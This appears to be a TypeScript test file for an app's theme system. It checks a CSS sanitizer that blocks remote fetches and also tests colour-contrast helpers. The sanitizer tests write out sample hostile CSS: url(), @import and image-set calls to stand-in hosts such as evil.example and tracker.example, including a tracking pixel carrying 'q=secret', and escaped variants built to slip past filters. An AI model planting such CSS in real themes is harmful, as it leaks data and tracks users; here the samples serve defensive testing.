import assert from 'node:assert/strict';
import { test } from 'node:test';
import {
  sanitizeThemeCssText,
  themeCssLoadsRemoteFiles,
  themeCssValueFetches,
} from './themeCss';
import {
  BUILT_IN_THEMES,
  buildThemeCssVariables,
  parseThemeFile,
  solveChipColorOklch,
  themeContrastRatio,
} from './themePalette';

test('themeCssValueFetches blocks remote url(), image-set(), src(), and escaped tricks', () => {
  assert.equal(themeCssValueFetches('url(https://evil.example/leak.png)'), true);
  assert.equal(themeCssValueFetches('url("https://evil.example/a.svg")'), true);
  assert.equal(themeCssValueFetches("url('//evil.example/x')"), true);
  assert.equal(themeCssValueFetches('image-set("a.png" 1x, "b.png" 2x)'), true);
  assert.equal(themeCssValueFetches('src("https://evil.example/f.woff2")'), true);
  assert.equal(themeCssValueFetches('\\75rl(https://evil.example/escape)'), true);

  assert.equal(themeCssValueFetches('url("data:image/svg+xml;utf8,<svg/>")'), false);
  assert.equal(themeCssValueFetches('url(#local-gradient)'), false);
  assert.equal(themeCssValueFetches('#164E63'), false);
  assert.equal(themeCssValueFetches('var(--c-accent)'), false);
});

test('sanitizeThemeCssText strips @import, escaped @import, and external url() while keeping safe rules', () => {
  const malicious = `
    @import url("https://tracker.example/fonts.css");
    @\\69mport "https://tracker.example/bypass.css";
    .card {
      background-image: url("https://tracker.example/pixel.png?q=secret");
      background: #FCFBF8;
      color: #12171D;
      border-image-source: image-set("https://tracker.example/1x.png" 1x);
      clip-path: url(#safe-clip);
    }
    .icon {
      mask-image: \\75rl("https://tracker.example/mask.svg");
      opacity: 0.9;
    }
  `;

  assert.equal(themeCssLoadsRemoteFiles(malicious), true);
  const result = sanitizeThemeCssText(malicious);
  assert.ok(result.strippedCount >= 4, `expected >=4 stripped rules, got ${result.strippedCount}`);
  assert.equal(/tracker\.example/i.test(result.css), false);
  assert.equal(/@import/i.test(result.css), false);
  assert.equal(/image-set\(/i.test(result.css), false);
  assert.match(result.css, /background:\s*#FCFBF8/i);
  assert.match(result.css, /color:\s*#12171D/i);
  assert.match(result.css, /url\(#safe-clip\)/i);
  assert.match(result.css, /opacity:\s*0\.9/i);
});

test('built-in editorial themes meet readable contrast including dark-mode destructive foreground', () => {
  assert.deepEqual(
    BUILT_IN_THEMES.map((t) => t.id),
    ['light', 'sepia', 'dark'],
  );
  for (const t of BUILT_IN_THEMES) {
    const ratio = themeContrastRatio(t.colors.ink, t.colors.paper);
    assert.ok(ratio >= 10, `${t.id} ink/paper contrast should be >= 10, got ${ratio.toFixed(2)}`);

    const vars = buildThemeCssVariables(t);
    const destructiveRatio = themeContrastRatio(
      vars['--destructive-foreground']!,
      vars['--destructive']!,
    );
    assert.ok(
      destructiveRatio >= 4.5,
      `${t.id} destructive foreground/bg contrast should be >= 4.5, got ${destructiveRatio.toFixed(2)}`,
    );
  }

  const imported = parseThemeFile({
    id: 'light',
    label: 'Archival Slate',
    appearance: 'dark',
    colors: { accent: '#60A5FA', paper: '#111827' },
    css: '@import url(https://bad.example/x.css); .x { color: red; }',
  });
  assert.equal(imported.ok, true);
  if (imported.ok) {
    assert.equal(imported.theme.id, 'light-custom');
    assert.equal(imported.hasBlockedRemoteCss, true);
    assert.equal(imported.theme.colors.accent, '#60A5FA');
  }

  const bad = parseThemeFile('{not valid json');
  assert.equal(bad.ok, false);
});

test('solveChipColorOklch guarantees >= 5:1 contrast across hues in light and dark modes', () => {
  for (const appearance of ['light', 'dark'] as const) {
    for (const hue of [15, 75, 145, 220, 290, 340]) {
      const chip = solveChipColorOklch(hue, appearance, 5.0);
      assert.ok(
        chip.contrast >= 5.0,
        `${appearance} hue ${hue} contrast should be >= 5.0, got ${chip.contrast.toFixed(2)}`,
      );
    }
  }
});
